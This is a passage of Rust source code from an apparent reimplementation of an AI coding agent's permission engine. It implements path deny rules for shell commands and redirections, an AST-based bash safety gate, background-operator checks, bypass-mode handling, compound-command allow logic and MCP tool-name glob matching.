    /// Shell-only bash command-injection safety ASK (the 2c layer). Splits the
    /// command into subcommands ([`crate::shell_command::split_command`], the
    /// claude-code `splitCommand` analogue), strips each subcommand's output
    /// redirection (matching TS, where `splitCommand` yields redirect-stripped
    /// subcommands and `checkPathConstraints` validates the redirect target
    /// separately — our 2b guard), and runs the
    /// [`crate::bash_security::bash_command_is_safe`] battery on each. Returns the
    /// FIRST subcommand's ask (1:1 with the per-subcommand
    /// `checkCommandAndSuggestRules` short-circuit), or `None` for a non-shell
    /// tool / no command / every subcommand safe.
    /// Deny an output redirection whose resolved target matches an `Edit(<path>)`
    /// CONTENT deny rule (claude-code `EUr`→`Ptt`, the `create`-op deny walk that
    /// runs before the containment ask). Returns a rule-typed `Deny` carrying the
    /// Native 2.1.289 `Permission to use Bash with command … has been denied.`
    /// explanation, or `None` when no simple write target matches. Walks sources
    /// in priority order; only `Edit(pattern)` CONTENT deny rules participate (a
    /// tool-wide `Edit` deny, and the read-op command-path deny walk, are
    /// documented follow-ups). Roots are supplied by the caller (guard is
    /// roots-gated like the sibling path guards).
    /// PATH-01: deny a bash command whose extracted command-path target matches
    /// a Read-deny (read op) / Edit-deny (write/create op) CONTENT rule
    /// (claude-code `EUr`→`Ptt`, the `Ww(...,"deny")` walk that runs before
    /// containment). Mirrors [`Self::output_redirect_deny`] but over the
    /// positional command paths, using Native 2.1.289's command-denial
    /// message rather than the path-containment Ask copy. Returns the FIRST match, or
    /// `None`.
    // Native yhs: after a dynamic directory change, test the relative read
    // under the directory prefixes of every configured Read restriction.
    fn unknown_cwd_read_candidates(
        &self,
        path: &str,
        sources: &[PermissionRuleSource],
        roots: &FsRoots,
    ) -> Vec<String> {
        if Path::new(path).is_absolute() || path.starts_with('~') {
            return vec![crate::filesystem::expand_path(path, roots)
                .to_string_lossy()
                .into_owned()];
        }
        let components = path
            .split(['/', '\\'])
            .filter(|part| !part.is_empty() && *part != ".")
            .skip_while(|part| *part == "..")
            .collect::<Vec<_>>();
        if components.is_empty() {
            return Vec::new();
        }
        let relative = components.join("/");
        let mut candidates = Vec::new();
        for source in sources {
            for rule in self
                .deny_rules
                .get(source)
                .into_iter()
                .flatten()
                .filter(|rule| rule.value.tool_name == "Read")
            {
                let Some(pattern) = rule.value.rule_content_text() else {
                    continue;
                };
                let (pattern, root) =
                    crate::filesystem::pattern_with_root(pattern, rule.source, roots);
                let root = root.unwrap_or_else(|| roots.cwd.clone());
                let parts = pattern
                    .split('/')
                    .filter(|part| !part.is_empty())
                    .collect::<Vec<_>>();
                for count in 0..parts.len().max(1) {
                    let candidate = root
                        .join(parts[..count].join("/"))
                        .join(&relative)
                        .to_string_lossy()
                        .into_owned();
                    if !candidates.contains(&candidate) {
                        candidates.push(candidate);
                    }
                }
            }
        }
        candidates
    }

    fn command_path_deny(
        &self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        command: &str,
        roots: &FsRoots,
    ) -> Option<PermissionResult> {
        let additional = self.additional_working_dirs.paths();
        let targets = self.shell_deny_roots(roots).into_iter().flat_map(|start| {
            crate::command_path_containment::command_path_deny_targets(command, &start, &additional)
        });
        let targets: Vec<_> = targets.collect();
        self.path_targets_deny(sources, tool_name, command, roots, &targets)
    }

    /// The walk of the `Read` and `Edit` deny rules over the files of a shell command.
    fn path_targets_deny(
        &self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        command: &str,
        roots: &FsRoots,
        targets: &[crate::command_path_containment::CommandPathTarget],
    ) -> Option<PermissionResult> {
        for target in targets {
            let rule_tool = if target.is_write { "Edit" } else { "Read" };
            let paths = if target.unresolved_cwd {
                self.unknown_cwd_read_candidates(&target.resolved, sources, roots)
            } else {
                vec![target.resolved.clone()]
            };
            for path in paths {
                for src in sources {
                    let Some(rules) = self.deny_rules.get(src) else {
                        continue;
                    };
                    if let Some(rule) = decide_in_source(rules, |rule| {
                        if rule.value.tool_name != rule_tool {
                            return RulePatternMatch::NoMatch;
                        }
                        let Some(pattern) = rule.value.rule_content_text() else {
                            return RulePatternMatch::NoMatch;
                        };
                        test_rule_pattern(&path, pattern, rule.source, rule.behavior, roots)
                    }) {
                        return Some(PermissionResult::Deny {
                            reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
                            explanation: Some(
                                format!(
                                "Permission to use {tool_name} with command {} has been denied.",
                                command.trim()
                            )
                                .into(),
                            ),
                            metadata: PermissionMetadata::default(),
                        });
                    }
                }
            }
        }
        None
    }

    fn output_redirect_deny(
        &self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        command: &str,
        roots: &FsRoots,
    ) -> Option<PermissionResult> {
        for target in self
            .shell_deny_roots(roots)
            .iter()
            .flat_map(|start| crate::path_constraints::write_redirect_targets(command, start))
        {
            for src in sources {
                let Some(rules) = self.deny_rules.get(src) else {
                    continue;
                };
                if let Some(rule) = decide_in_source(rules, |rule| {
                    if rule.value.tool_name != "Edit" {
                        return RulePatternMatch::NoMatch;
                    }
                    let Some(pattern) = rule.value.rule_content_text() else {
                        return RulePatternMatch::NoMatch;
                    };
                    test_rule_pattern(&target, pattern, rule.source, rule.behavior, roots)
                }) {
                    return Some(PermissionResult::Deny {
                        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
                        explanation: Some(
                            format!(
                                "Permission to use {tool_name} with command {} has been denied.",
                                command.trim()
                            )
                            .into(),
                        ),
                        metadata: PermissionMetadata::default(),
                    });
                }
            }
        }
        None
    }

    fn input_redirect_deny(
        &self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        command: &str,
        roots: &FsRoots,
    ) -> Option<PermissionResult> {
        for target in self
            .shell_deny_roots(roots)
            .iter()
            .flat_map(|start| crate::path_constraints::read_redirect_targets(command, start))
        {
            for src in sources {
                let Some(rules) = self.deny_rules.get(src) else {
                    continue;
                };
                if let Some(rule) = decide_in_source(rules, |rule| {
                    if rule.value.tool_name != "Read" {
                        return RulePatternMatch::NoMatch;
                    }
                    let Some(pattern) = rule.value.rule_content_text() else {
                        return RulePatternMatch::NoMatch;
                    };
                    test_rule_pattern(&target, pattern, rule.source, rule.behavior, roots)
                }) {
                    return Some(PermissionResult::Deny {
                        reason: PermissionDecisionReason::MatchedRule { rule: rule.clone() },
                        explanation: Some(
                            format!(
                                "Permission to use {tool_name} with command {} has been denied.",
                                command.trim()
                            )
                            .into(),
                        ),
                        metadata: PermissionMetadata::default(),
                    });
                }
            }
        }
        None
    }

    /// EDIT-READDENY-02: `CZn(path, ctx)` — is the Edit target covered by a
    /// Read deny rule? 1:1 with claude-code 2.1.211:
    /// ```text
    /// function CZn(e,t){
    ///   if(h8(t,Est,U2(t).filter((n)=>!$$y.has(n.source)))!==null)return!0;
    ///   if(rws(t,"read","deny").size===0)return!1;
    ///   return Yy(e).some((n)=>Ww(n,t,"read","deny")!==null)}
    /// ```
    /// (1) a TOOL-WIDE Read deny rule from a source not excluded by Native's
    /// `xl`, OR (2) a Read-deny CONTENT rule covering a Native path spelling.
    /// Roots-gated (returns `false` without roots).
    fn edit_covered_by_read_deny(&self, tool_name: &str, input: &Utf16JsonProjection) -> bool {
        if self.roots.is_none() {
            return false;
        }
        // (1) tool-wide Read deny rule from sources Native does not exclude.
        let tool_wide_sources = native_read_tool_wide_deny_sources();
        if self
            .first_match(
                &self.deny_rules,
                &tool_wide_sources,
                "Read",
                input,
                false,
                &[],
            )
            .is_some()
        {
            return true;
        }
        // (2) Read-deny CONTENT rule covering a Native spelling.
        self.first_read_deny_match(&SOURCES_BY_PRIORITY, tool_name, input)
            .is_some()
    }

    /// BGOP-01: the `&` background-operator allow→ask downgrade — 1:1 with
    /// claude-code `Yqr`. Given the FINAL permission result, returns
    /// `Some(background_ask)` when the result is an ALLOW for a shell command
    /// that (a) contains `&`, (b) is not the sandbox-auto-allow grant (`hTt`
    /// reason, exempt), and (c) either fails to parse or whose AST contains a
    /// background `&` operator (or an ERROR node) per `XAu`. `None` keeps the
    /// original allow. Backgrounding defers execution past approval-time safety
    /// checks, so the forced ask is a SafetyCheck with `classifier_approvable:
    /// false`.
    #[cfg(feature = "bash-ast")]
    fn background_operator_ask(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        result: &PermissionResult,
    ) -> Option<PermissionResult> {
        if !shell_command::is_shell_tool(tool_name) {
            return None;
        }
        let PermissionResult::Allow { reason, .. } = result else {
            return None;
        };
        let command = shell_command::command_from_input(input)?;
        if !command.contains('&') {
            return None;
        }
        // Sandbox auto-allow (`hTt`) is exempt.
        if matches!(
            reason,
            PermissionDecisionReason::Other { reason }
                if reason.string_units("") == Some("Auto-allowed with sandbox (autoAllowBashIfSandboxed enabled)".encode_utf16().collect())
        ) {
            return None;
        }
        // Keep the allow only when the parse SUCCEEDS and shows NO background
        // operator (`o && o!==NCe && !XAu(o)`); an unparseable command
        // (`parse_raw` → `None`) is treated as "cannot confirm" → downgrade.
        if let Some(tree) = crate::bash_tree_sitter::parse_raw(command) {
            if !has_background_operator(tree.root_node()) {
                return None;
            }
        }
        Some(ask_background_operator(tool_name))
    }

    /// Whether bypassPermissions is in effect for this call — 1:1 with
    /// claude-code U1g's `p = d==="bypassPermissions" || (d==="plan" &&
    /// isBypassPermissionsModeAvailable)`, subject to the killswitch. Threaded
    /// into the guard block so guard ASKS (except dangerous rm/rmdir) are
    /// overridden to allow (BYPASS-01).
    fn bypass_active(&self, mode: PermissionMode) -> bool {
        if self.bypass_killswitch_active {
            return false;
        }
        mode == PermissionMode::BypassPermissions
            || (mode == PermissionMode::Plan
                && self.bypass_permissions_available
                // `zj`'s third conjunct, `!Ae()` — plan counts as bypass only
                // in an interactive session. See [`Self::interactive_session`].
                && self.interactive_session)
    }

    /// Resolve a per-tool GUARD ask against the bypass override (BYPASS-01) and
    /// the tool-wide allow walk (ALLOWOVER-01), 1:1 with the tail of claude-code
    /// `U1g`:
    /// ```text
    /// if(l.behavior==="ask" && (f || !p && (Are(...)||sandboxOverride||qRu))) return l;
    /// if(p) return {behavior:"allow", decisionReason:{type:"mode",mode:d}};
    /// let m=nes(...); if(m) return {behavior:"allow", ..., rule:m};
    /// return l;
    /// ```
    /// where `f` = the ask is a safetyCheck whose reason starts with "Dangerous
    /// rm/rmdir operation". A SafetyCheck ask (our dangerous-removal guards) is
    /// returned unchanged — it survives BOTH bypass and the tool-wide allow. A
    /// type-`other` guard ask (path/sed/injection/PowerShell containment) is
    /// (a) overridden to allow under bypass, else (b) overridden to allow by a
    /// matching TOOL-WIDE allow rule (`nes`, tool-wide only, no glob), else
    /// (c) returned as the ask. Non-`Ask` results (guard DENYs) pass through
    /// unchanged — deny short-circuits before bypass in CC.
    fn resolve_guard_ask(
        &self,
        ask: PermissionResult,
        bypass: bool,
        mode: PermissionMode,
        sources: &[PermissionRuleSource],
        tool_name: &str,
    ) -> PermissionResult {
        let PermissionResult::Ask { reason, .. } = &ask else {
            return ask;
        };
        if let PermissionDecisionReason::SafetyCheck { reason, .. } = reason {
            let dangerous_rm =
                crate::source_input::starts_with_text(reason, "Dangerous rm operation")
                    || crate::source_input::starts_with_text(reason, "Dangerous rmdir operation");
            // A non-dangerous-rm safetyCheck ask is suppressed under bypass
            // (matches CC's `f` predicate); dangerous-rm asks always survive.
            if bypass && !dangerous_rm {
                return allow_with_mode(mode);
            }
            return ask;
        }
        // type-`other` guard ask.
        if bypass {
            return allow_with_mode(mode);
        }
        if let Some(rule) = self.tool_wide_allow_match(sources, tool_name, mode) {
            return allow_with_rule(rule);
        }
        ask
    }

    /// The TOOL-WIDE allow walk (`nes`): the first ALLOW rule with no content
    /// (`ruleContent === void 0`) whose tool name matches (exact / MCP
    /// server-level, NO glob — `nes` uses default opts) and that is available in
    /// the effective mode ([`Self::rule_is_available_in_mode`], the auto-mode
    /// dangerous-rule read filter). Consulted by [`Self::resolve_guard_ask`] so
    /// a blanket allow overrides a type-`other` guard ask.
    fn tool_wide_allow_match(
        &self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        mode: PermissionMode,
    ) -> Option<&PermissionRule> {
        for src in sources {
            if let Some(rules) = self.allow_rules.get(src) {
                if let Some(rule) = rules.iter().find(|r| {
                    r.value.rule_content.is_none()
                        && self.rule_is_available_in_mode(r, mode)
                        && tool_wide_name_matches(&r.value.tool_name, tool_name)
                }) {
                    return Some(rule);
                }
            }
        }
        None
    }

    fn shell_bash_safety_ask(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        #[cfg(feature = "bash-ast")] parsed: Option<
            &crate::bash_ast_security::ParseForSecurityResult,
        >,
    ) -> Option<PermissionResult> {
        if !shell_command::is_shell_tool(tool_name) {
            return None;
        }
        let command = shell_command::command_from_input(input)?;

        // ── AST-authoritative safety gate (claude-code 2.1.195). When the
        // tree-sitter grammar is available, the AST verdict is authoritative:
        //   • TooComplex      → ask (cannot be statically analyzed)
        //   • Simple + Deny   → ask (a dangerous construct was found)
        //   • Simple + Ok     → clean parse, no dangerous semantics → the legacy
        //                       regex battery is intentionally SKIPPED (matching
        //                       the binary's `astParseSucceeded` gate)
        //   • ParseUnavailable→ fall through to the legacy battery below
        // SAFETY: `parse_for_security` is conservative (it OVER-marks TooComplex,
        // verified zero under-ask), and `check_semantics` is reconciled to the
        // 2.1.195 binary superset, so `Simple+Ok ⊆ the binary's allow-set` — the
        // flip can only ask MORE than the binary, never less.
        #[cfg(feature = "bash-ast")]
        {
            use crate::bash_ast_security::{
                check_semantics, parse_for_security, ParseForSecurityResult, SemanticCheckResult,
            };
            let parsed_owned;
            let verdict = match parsed {
                Some(p) => p,
                None => {
                    parsed_owned = parse_for_security(command);
                    &parsed_owned
                }
            };
            match verdict {
                ParseForSecurityResult::TooComplex { reason } => {
                    // `zU(p.reason)` — the read block escalates an unparsable
                    // command ahead of the ordinary bash-safety ask.
                    if let Some(escalated) =
                        self.read_block_unanalyzable_ask(tool_name, command, reason)
                    {
                        return Some(escalated);
                    }
                    return Some(ask_bash_safety(tool_name, reason.clone()));
                }
                ParseForSecurityResult::Simple { commands } => {
                    if let SemanticCheckResult::Deny { reason } = check_semantics(commands) {
                        // `zU(E.reason)` — same escalation on the semantics path.
                        if let Some(escalated) =
                            self.read_block_unanalyzable_ask(tool_name, command, &reason)
                        {
                            return Some(escalated);
                        }
                        return Some(ask_bash_safety(tool_name, reason));
                    }
                    return None;
                }
                ParseForSecurityResult::ParseUnavailable => {
                    // Grammar could not parse this command — fall through to the
                    // legacy regex battery (which never early-allows).
                }
            }
        }

        for sub in shell_command::split_command(command) {
            let stripped = shell_command::strip_output_redirections(&sub);
            if let crate::bash_security::BashSafetyVerdict::Ask { message } =
                crate::bash_security::bash_command_is_safe(&stripped)
            {
                return Some(ask_bash_safety(tool_name, message));
            }
        }
        None
    }

    fn shell_overlength_bash_ask(
        tool_name: &str,
        input: &Utf16JsonProjection,
    ) -> Option<PermissionResult> {
        if !matches!(tool_name, "Bash" | "Shell") {
            return None;
        }
        let command = shell_command::command_from_input(input)?;
        if command.encode_utf16().count() <= 10_000 {
            return None;
        }
        Some(ask_bash_safety(
            tool_name,
            "Parser aborted (timeout, resource limit, or over-length)".to_string(),
        ))
    }

    /// Shell-only read-only inference (the 3c layer). `true` iff this is a shell
    /// tool whose command is wholly read-only
    /// ([`crate::read_only_command::command_is_read_only`]).
    fn shell_is_read_only(tool_name: &str, input: &Utf16JsonProjection) -> bool {
        if !shell_command::is_shell_tool(tool_name) {
            return false;
        }
        shell_command::command_from_input(input)
            .is_some_and(crate::read_only_command::command_is_read_only)
    }

    /// Compound-command allow composition (the 3d layer) — claude-code
    /// `bashToolHasPermission`'s per-subcommand
    /// `subcommandPermissionDecisions.every(_ => _.behavior === 'allow')`
    /// (`bashPermissions.ts:2239-2385`). For a shell command that splits into
    /// MORE THAN ONE subcommand, returns `Some(Allow)` iff EVERY subcommand is
    /// independently allowable via one of TS `bashToolCheckPermission`'s
    /// allow-producing steps:
    /// - a CONTENT allow RULE covering the subcommand
    ///   ([`shell_command::command_fully_allowed`] per subcommand — roots-gated,
    ///   mirroring [`Self::shell_allow`]'s gating and matching TS steps 4/5), OR
    /// - the read-only inference ([`crate::read_only_command::command_is_read_only`]
    ///   — roots-independent, TS step 7), OR
    /// - the `AcceptEdits` mode auto-allow (base command in
    ///   [`ACCEPT_EDITS_ALLOWED_COMMANDS`], TS step 6).
    ///
    /// This composes the homogeneous [`Self::shell_allow`] (all-rule) and
    /// [`Self::shell_is_read_only`] (all-read-only) layers PER-SUBCOMMAND, so a
    /// MIXED compound (`gh pr view … || true` = rule-allowed `gh pr view` + a
    /// read-only `true`) is allowed exactly as TS's `.every(allow)` does. Runs
    /// only for a genuine compound (`subs.len() >= 2`): a single subcommand that
    /// is rule-allowed / read-only / mode-allowed was already handled by the
    /// homogeneous layers above, so this never changes single-command outcomes.
    ///
    /// SAFE DIRECTION: the deny/ask rule walks and the dangerous-removal /
    /// path-constraint / bash-safety / sed guards all ran on the whole command
    /// before this layer (1:1 with TS, whose per-subcommand deny/ask already
    /// short-circuited through those same walks). A subcommand counted as
    /// read-only cannot be a writer; a rule-allowed subcommand matched an
    /// explicit allow rule; an `AcceptEdits`-mode subcommand's base is on the
    /// narrow allowlist (and a dangerous `rm` / unsafe `sed` already asked
    /// above). So this can only allow a compound whose every part is genuinely
    /// safe — it never over-allows.
    fn shell_compound_allow(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        sources: &[PermissionRuleSource],
        mode: PermissionMode,
    ) -> Option<PermissionResult> {
        if !shell_command::is_shell_tool(tool_name) {
            return None;
        }
        let command = shell_command::command_from_input(input)?;
        let subs = shell_command::split_command(command);
        // Only a genuine compound needs composing; single commands were handled
        // by the homogeneous allow / read-only layers above.
        if subs.len() < 2 {
            return None;
        }
        // Gather this call's CONTENT allow rules across all sources (mirrors
        // `shell_allow`'s content aggregation). Roots-gated: shell content
        // matching is meaningless without roots (as in `shell_allow`), so
        // without roots the rule-allow arm contributes nothing and each
        // subcommand must be read-only (or `AcceptEdits`-mode-allowed) — exactly
        // the behavior of the roots-gated `shell_allow` being skipped.
        let contents: Vec<&str> = if self.roots.is_some() {
            let mut v: Vec<&str> = Vec::new();
            for src in sources {
                if let Some(rules) = self.allow_rules.get(src) {
                    for r in rules {
                        if self.rule_is_available_in_mode(r, mode)
                            && r.value.tool_name == tool_name
                            && r.value.rule_content.is_some()
                        {
                            if let Some(c) = r.value.rule_content_text() {
                                v.push(c);
                            }
                        }
                    }
                }
            }
            v
        } else {
            Vec::new()
        };
        let accept_edits = mode == PermissionMode::AcceptEdits;
        let all_allowed = subs.iter().all(|sub| {
            // Allow RULE covering this single subcommand (TS steps 4/5).
            (!contents.is_empty() && shell_command::command_fully_allowed(&contents, sub))
                // Read-only inference (TS step 7, roots-independent).
                || crate::read_only_command::command_is_read_only(sub)
                // `AcceptEdits` mode auto-allow: base command on the narrow
                // allowlist (TS step 6). A dangerous `rm` / unsafe `sed` already
                // asked above, so a surviving allowlisted base is safe to allow
                // unless it writes a protected file.
                || (accept_edits
                    && base_command(sub)
                        .is_some_and(|base| ACCEPT_EDITS_ALLOWED_COMMANDS.contains(&base))
                    && self
                        .roots
                        .as_ref()
                        .is_none_or(|roots| self.touches_no_protected_file(sub, roots)))
        });
        if all_allowed {
            Some(allow_compound())
        } else {
            None
        }
    }
}

/// Base (first) command word of a subcommand — TS `trimmedCmd.split(/\s+/)[0]`.
/// Returns `None` for an empty subcommand.
fn base_command(sub: &str) -> Option<&str> {
    sub.split_whitespace().next()
}

/// Whether `sub` is a `sed` subcommand for the redirect-borne / `xDs` gate. The
/// oracle `_gd` gates `xDs` on `ygd(o)!==null`, which unquotes and strips safe
/// wrappers before checking the command name. Under `bash-ast` this uses that
/// unquoting/wrapper-aware `kds` so a quoted (`"sed"`) or wrapped (`command sed`,
/// `\sed`) invocation still enters the gate; the bare `base_command == "sed"` is
/// kept as a floor and is the only check on the minimal build (where the
/// redirect-borne branch is a documented no-op anyway).
fn subcommand_is_sed(sub: &str) -> bool {
    #[cfg(feature = "bash-ast")]
    {
        if crate::sed_redirect_borne::is_sed_command(sub) {
            return true;
        }
    }
    base_command(sub) == Some("sed")
}

/// Parsed MCP tool/rule name — 1:1 with claude-code
/// `mcpInfoFromString` (`services/mcp/mcpStringUtils.ts:19-31`).
struct McpInfo<'a> {
    server_name: &'a str,
    /// `None` for a server-level name (`mcp__server`); `Some("tool")` for a
    /// fully-qualified name; `Some("*")` for the explicit wildcard.
    tool_name: Option<&'a str>,
}

/// Split `mcp__<server>[__<tool…>]` into its parts, or `None` for a non-MCP
/// string. Mirrors TS `mcpInfoFromString`: requires the `mcp` prefix and a
/// non-empty server; everything after the server (joined back with `__`) is the
/// tool name, or `None` when absent.
fn mcp_info_from_string(s: &str) -> Option<McpInfo<'_>> {
    let mut parts = s.splitn(3, "__");
    let mcp_part = parts.next()?;
    if mcp_part != "mcp" {
        return None;
    }
    let server_name = parts.next().filter(|p| !p.is_empty())?;
    // `splitn(3, ..)` keeps everything after the second `__` (incl. further
    // `__`) intact as the tool name — matching TS `toolNameParts.join('__')`.
    let tool_name = parts.next();
    Some(McpInfo {
        server_name,
        tool_name,
    })
}

/// Does a TOOL-WIDE rule name match a tool — 1:1 with the tool-name branch of
/// claude-code `toolMatchesRule` (`permissions.ts:251-268`). Exact name match,
/// OR an MCP server-level rule: `mcp__server` (or `mcp__server__*`) matches any
/// `mcp__server__tool` of that server.
///
/// `pub` so the orchestrator's wire-tool deny filter
/// ([`PermissionPolicy::tool_wide_deny_names`] → consumer in `build_wire_tools`)
/// strips denied tools BEFORE the model sees them using the SAME matcher the
/// runtime check uses (claude-code `filterToolsByDenyRules`, `tools.ts:262-269`).
#[must_use]
pub fn tool_wide_name_matches(rule_tool_name: &str, tool_name: &str) -> bool {
    // The public matcher keeps the ALLOW-walk semantics (claude-code `nes`
    // uses default opts, `globMatching:false`): exact name or MCP server-level
    // prefix, no glob. The DENY/ASK walks use the glob-aware variant below.
    tool_wide_name_matches_opts(rule_tool_name, tool_name, false)
}

/// Native `jW`: source-alias keys whose effective `Options.toolAliases` value
/// is the canonical tool name. The projection is read as JavaScript
/// `Object.entries`, including integer-index key ordering and last-wins
/// duplicate properties, while key/value UTF-16 units remain intact.
#[must_use]
pub fn native_tool_alias_source_units(
    aliases: Option<&Utf16JsonProjection>,
    canonical_tool_units: &[u16],
) -> Vec<Vec<u16>> {
    let Some(aliases) = aliases else {
        return Vec::new();
    };
    let Some(mut entries) = aliases.object_entries() else {
        return Vec::new();
    };
    entries.sort_by(|left, right| {
        match (
            native_js_array_index(left.code_units),
            native_js_array_index(right.code_units),
        ) {
            (Some(left), Some(right)) => left.cmp(&right),
            (Some(_), None) => std::cmp::Ordering::Less,
            (None, Some(_)) => std::cmp::Ordering::Greater,
            (None, None) => std::cmp::Ordering::Equal,
        }
    });
    entries
        .into_iter()
        .filter_map(|entry| {
            let target = entry.value.code_units()?;
            (target == canonical_tool_units).then(|| entry.code_units.to_vec())
        })
        .collect()
}

fn native_js_array_index(key_units: &[u16]) -> Option<u32> {
    let key = String::from_utf16(key_units).ok()?;
    let index = key.parse::<u32>().ok()?;
    (index != u32::MAX && index.to_string() == key).then_some(index)
}

fn native_tool_alias_target_units(
    aliases: Option<&Utf16JsonProjection>,
    alias_source_units: &[u16],
) -> Option<Vec<u16>> {
    aliases?
        .object_entries()?
        .into_iter()
        .find(|entry| entry.code_units == alias_source_units)
        .and_then(|entry| entry.value.code_units().map(<[u16]>::to_vec))
}

/// Shared `Jqe` projection for MCP reminders and provider-visible tool pools.
#[must_use]
pub fn native_deny_context_matches_tool_name(
    context: &lingxi_core::host::permission_gate::NativeMcpDenyContext,
    tool_name: &str,
) -> bool {
    PermissionPolicy::native_deny_context_matches_tool_name(context, tool_name)
}

/// Native `P`'s tool-name matcher for a single source rule. Deny/ask use glob
/// matching; allow uses neither glob nor proxy expansion. With proxy expansion
/// enabled, Native `oZ` resolves a rule's one-hop alias target, and a glob can
/// match the candidate tool's alias-source names. MCP server-prefix matching
/// remains on the canonical candidate, as it is in Native `coversMcpTool`.
#[must_use]
pub fn native_tool_wide_rule_matches(
    rule_tool_name: &str,
    tool_name: &str,
    aliases: Option<&Utf16JsonProjection>,
    glob_matching: bool,
    proxy_expansion: bool,
) -> bool {
    if tool_wide_name_matches_opts(rule_tool_name, tool_name, glob_matching) {
        return true;
    }
    if !proxy_expansion {
        return false;
    }

    let tool_units = tool_name.encode_utf16().collect::<Vec<_>>();
    let rule_units = rule_tool_name.encode_utf16().collect::<Vec<_>>();
    if native_tool_alias_target_units(aliases, &rule_units).as_deref()
        == Some(tool_units.as_slice())
    {
        return true;
    }
    glob_matching
        && rule_tool_name.contains('*')
        && native_tool_alias_source_units(aliases, &tool_units)
            .iter()
            .any(|alias| glob_name_matches_units(&rule_units, &alias))
}

/// Match the Native `LTr`/`h` wildcard language against exact alias-source UTF-16
/// units. Alias keys may contain lone surrogates and remain searchable as-is.
fn glob_name_matches_units(pattern: &[u16], value: &[u16]) -> bool {
    let mut matched = vec![false; value.len() + 1];
    matched[0] = true;
    for pattern_unit in pattern {
        if *pattern_unit == b'*' as u16 {
            for index in 1..=value.len() {
                matched[index] |= matched[index - 1];
            }
        } else {
            for index in (1..=value.len()).rev() {
                matched[index] = matched[index - 1] && value[index - 1] == *pattern_unit;
            }
            matched[0] = false;
        }
    }
    matched[value.len()]
}

/// Native `S`'s source-dependent content alias branch. Only the source-bound
/// Bash whitespace rule and Read/Edit-family negated path rules are inherited
/// through aliases; ordinary content rules do not blanket-deny an aliased
/// tool. The second `S` arm renames a canonical rule to the matching alias
/// source, matching Native `H(m,n)`.
#[must_use]
pub fn native_rule_content_alias_matches(
    rule_tool_name: &str,
    canonical_tool_name: &str,
    behavior: PermissionBehavior,
    content: &Utf16JsonProjection,
    aliases: Option<&Utf16JsonProjection>,
    proxy_expansion: bool,
) -> bool {
    let canonical_units = canonical_tool_name.encode_utf16().collect::<Vec<_>>();
    native_tool_alias_source_units(aliases, &canonical_units)
        .iter()
        .any(|alias| {
            alias.as_slice() != canonical_units.as_slice()
                && ((proxy_expansion
                    && native_rule_content_matches_alias_source(
                        rule_tool_name,
                        behavior,
                        content,
                        alias,
                    ))
                    || (rule_tool_name == canonical_tool_name
                        && String::from_utf16(alias).is_ok_and(|alias_name| {
                            native_rule_content_matches_alias_source(
                                &alias_name,
                                behavior,
                                content,
                                alias,
                            )
                        })))
        })
}

/// Native `y` for one rule and one alias source. This intentionally excludes
/// ALLOW content rules and matches the source's action-specific Read/Edit
/// family table plus its Bash whitespace sentinel.
#[must_use]
pub fn native_rule_content_matches_alias_source(
    rule_tool_name: &str,
    behavior: PermissionBehavior,
    content: &Utf16JsonProjection,
    alias_source_units: &[u16],
) -> bool {
    if behavior == PermissionBehavior::Allow {
        return false;
    }
    let Some(content_units) = content.string_units("") else {
        return false;
    };
    if rule_tool_name == "Bash" {
        return alias_source_units == "Bash".encode_utf16().collect::<Vec<_>>()
            && !content_units.is_empty()
            && content_units
                .iter()
                .all(|unit| *unit == b'*' as u16 || native_javascript_whitespace(*unit));
    }
    if !native_special_path_negation_content(&content_units) {
        return false;
    }
    let family: &[&str] = match (rule_tool_name, behavior) {
        ("Read", PermissionBehavior::Deny) => &["Read", "Grep", "Glob", "Edit", "Write"],
        ("Read", PermissionBehavior::Ask) => &["Read", "Grep", "Glob"],
        ("Edit", PermissionBehavior::Deny | PermissionBehavior::Ask) => {
            &["Edit", "Write", "NotebookEdit"]
        }
        _ => return false,
    };
    family
        .iter()
        .any(|name| alias_source_units == name.encode_utf16().collect::<Vec<_>>())
}

fn native_special_path_negation_content(content: &[u16]) -> bool {
    const SLASH: u16 = b'/' as u16;
    const STAR: u16 = b'*' as u16;
    if !content.starts_with(&[SLASH, SLASH]) {
        return false;
    }
    let mut normalized = Vec::with_capacity(content.len());
    for unit in content {
        if *unit != SLASH || normalized.last().copied() != Some(SLASH) {
            normalized.push(*unit);
        }
    }
    let mut index = 1;
    if normalized.get(index..index + 4) == Some(&[SLASH, STAR, STAR, SLASH]) {
        index += 4;
    }
    let star_start = index;
    while normalized.get(index) == Some(&STAR) {
        index += 1;
    }
    if index == star_start {
        return false;
    }
    if normalized.get(index..index + 3) == Some(&[SLASH, STAR, STAR]) {
        index += 3;
    }
    index == normalized.len()
}

fn native_javascript_whitespace(unit: u16) -> bool {
    matches!(
        unit,
        0x0009..=0x000D
            | 0x0020
            | 0x00A0
            | 0x1680
            | 0x2000..=0x200A
            | 0x2028
            | 0x2029
            | 0x202F
            | 0x205F
            | 0x3000
            | 0xFEFF
    )
}

/// Glob-aware tool-wide name matcher for Native permission `URu`; its name-glob
/// branch follows the Claude Code 2.1.295 `LTr`/`h` pattern language.
///
/// `glob == true` (the DENY walk `h8` and ASK walk `kqe`, both passing
/// `globMatching:!0`) enables:
///   - a rule `toolName` containing `*` matches the `LTr`/`h` language: literal
///     prefix/suffix plus ordered literal segments separated by wildcards;
///     e.g. `Web*` matches `WebFetch`/`WebSearch`;
///   - the MCP tool-part is glob-matched (`mcp__server__foo*` matches
///     `mcp__server__footool`).
///
/// `glob == false` (the ALLOW walk `nes`, default opts) keeps exact-name /
/// MCP server-level matching only. Runtime `toolAliases` and
/// source-dependent `proxyExpansion` are applied by
/// [`native_tool_wide_rule_matches`] around this base name matcher. Legacy
/// static aliases remain normalized at parse time
/// ([`crate::rule::normalize_legacy_tool_name`]).
#[must_use]
fn tool_wide_name_matches_opts(rule_tool_name: &str, tool_name: &str, glob: bool) -> bool {
    if rule_tool_name == tool_name {
        return true;
    }
    // Whole-name glob (`n&&UJe(toolName)&&bpi(toolName,i)`): applies to plain
    // AND MCP rule names that contain `*`.
